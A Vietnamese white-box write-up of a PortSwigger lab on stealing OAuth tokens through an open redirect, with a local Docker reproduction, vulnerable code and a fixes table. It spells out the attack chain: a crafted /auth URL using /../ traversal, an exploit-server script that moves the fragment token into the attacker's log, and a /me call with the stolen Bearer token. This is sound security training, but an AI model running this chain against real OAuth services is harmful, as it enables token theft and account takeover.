# Lab: Stealing OAuth access tokens via an open redirect (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Python/aiohttp + Docker)
>
> **Mục tiêu:** chain một danh sách trắng (whitelist) `redirect_uri` lỗi — dễ bị đi xuyên thư mục (path traversal) bằng `/../` — với một lỗi chuyển hướng mở (open redirect) trên blog, nhằm đánh cắp **access token** của admin theo luồng implicit (implicit flow), gọi `/me` với token đó rồi nộp API key của admin.
>
> **Tài khoản:** social `wiener:peter`

Bản tái hiện white-box: một process đóng vai **blog** (`blog.lvh.me:4400`), **mạng xã hội** (`social.lvh.me:4400`) và **exploit server** (`exploit.lvh.me:4400`).

---

## 1. TL;DR — chạy ngay

```bash
docker compose up --build
```

| Site | URL | Vai trò |
|---|---|---|
| Blog | http://blog.lvh.me:4400 | client app, open redirect tại `/post/next?path=` |
| Mạng xã hội | http://social.lvh.me:4400 | OAuth provider (implicit flow, kiểm tra `redirect_uri` lỗi) |
| Exploit server | http://exploit.lvh.me:4400 | script bắt token + access log |

```bash
python tests/verify_open_redirect.py   # toàn bộ chuỗi (plain Python, không cần deps)
```

---

## 2. Thử thách

Ba lỗ hổng chain lại với nhau:

1. **Danh sách trắng (whitelist) lỗi** — dịch vụ OAuth kiểm tra `redirect_uri` chỉ theo tiền tố (phải bắt đầu bằng origin của blog) và không bao giờ chuẩn hóa đường dẫn, nên `…/oauth-callback/../post?postId=1` vẫn vượt qua được.
2. **Luồng implicit (implicit flow)** — `response_type=token` đặt access token vào **phân đoạn URL (URL fragment)** của redirect (`#access_token=…`) — phần mà server không bao giờ thấy, nhưng trình duyệt giữ nguyên qua các lần redirect.
3. **Lỗi chuyển hướng mở (open redirect) trên blog** — `/post/next?path=…` redirect tới bất kỳ URL tuyệt đối nào.

Chain cả ba sẽ đưa trình duyệt của nạn nhân (cùng fragment của nó) tới exploit server; một script đặt tại đó biến fragment thành query string, và token rơi vào access log.

---

## 3. Giải từng bước (bám sát solution chính thức)

1. Đăng nhập qua social media và để ý token đến tại `/oauth-callback#access_token=…`.
2. Trong `/auth`, một `redirect_uri` bên ngoài bị **chặn** — nhưng nối thêm `/../post?postId=1` vào giá trị nằm trong danh sách trắng thì lại được **chấp nhận** (không chuẩn hóa). Forward nó và bạn sẽ đáp xuống một blog post với token vẫn còn trong fragment.
3. Audit blog: tính năng "Next post" hoạt động qua `/post/next?path=…` — một open redirect chấp nhận cả URL tuyệt đối.
4. Xây dựng chain URL:

```
/auth?client_id=…&redirect_uri=http://blog…/oauth-callback/../post/next?path=http://exploit…/exploit&response_type=token&scope=openid%20profile%20email&nonce=399721827
```

5. Trên exploit server, host script `window.location = '/?'+document.location.hash.substr(1)` — nó viết lại fragment thành query string để token ghi được vào access log.
6. Deliver exploit; token của nạn nhân xuất hiện trong log dưới dạng `GET /?access_token=…`.
7. Gửi `GET /me` với token Bearer (Bearer token) trong header `Authorization: Bearer STOLEN` → nhận `apikey` của admin. Nộp nó.

Transcript thô ([evidence/raw-open-redirect-transcript.txt](evidence/raw-open-redirect-transcript.txt)).

---

## 4. White-box: code lỗ hổng

**Danh sách trắng chỉ kiểm tra tiền tố, không chuẩn hóa** (`server.py` → `social_auth`):

```python
if not redirect_uri.startswith(BLOG_ORIGIN + "/"):
    return web.Response(status=400, text="redirect_uri not allowed")
# … "/oauth-callback/../post/next?path=…" VƯỢT QUA: không chuẩn hóa đường dẫn (path normalization)
```

**Fragment của luồng implicit (implicit flow)** (cùng handler): `return web.HTTPFound(f"{redirect_uri}#access_token={token}…")`.

**Open redirect (lỗi chuyển hướng mở)** (`server.py` → `post_next`): `return web.HTTPFound(request.query.get("path", "/"))` — bất kỳ giá trị nào, kể cả URL tuyệt đối.

Luồng dữ liệu:

```
victim → GET /auth?redirect_uri=…/oauth-callback/../post/next?path=EXPLOIT/exploit&response_type=token
   → 302 blog /post/next?path=EXPLOIT/exploit#access_token=VICTIM-TOKEN
   → 302 EXPLOIT/exploit#access_token=VICTIM-TOKEN      (fragment được giữ nguyên!)
   → script: window.location='/?'+hash → GET /?access_token=VICTIM-TOKEN (ghi vào log)
attacker → GET /me (Bearer VICTIM-TOKEN) → apikey của admin → submit → solved
```

---

## 5. Cách khắc phục

| Tầng | Lỗ hổng | Khắc phục |
|---|---|---|
| Kiểm tra `redirect_uri` | chỉ khớp tiền tố, không chuẩn hóa | khớp chuỗi chính xác sau khi chuẩn hóa theo RFC 3986; từ chối `/../` |
| Open redirect | `/post/next?path=` chấp nhận URL tuyệt đối | chỉ cho phép đường dẫn tương đối (allowlist) |
| Luồng | implicit flow làm lộ token về phía client | ưu tiên authorization-code + PKCE |
| Xử lý fragment | script phía client có thể exfiltrate fragment | CSP, thận trọng với đích redirect, không đặt token trong URL |

---

## 6. Checklist học tập

- [ ] Giải thích vì sao fragment sống sót qua các lần redirect nhưng không bao giờ đến trực tiếp server.
- [ ] Vượt qua danh sách trắng (whitelist) `redirect_uri` bằng `/../`.
- [ ] Nhận diện open redirect và chain nó với bypass đi xuyên thư mục (path traversal).
- [ ] Bắt token của admin qua script fragment-to-query và đọc API key của họ từ `/me`.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Stealing OAuth access tokens via an open redirect](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect).*
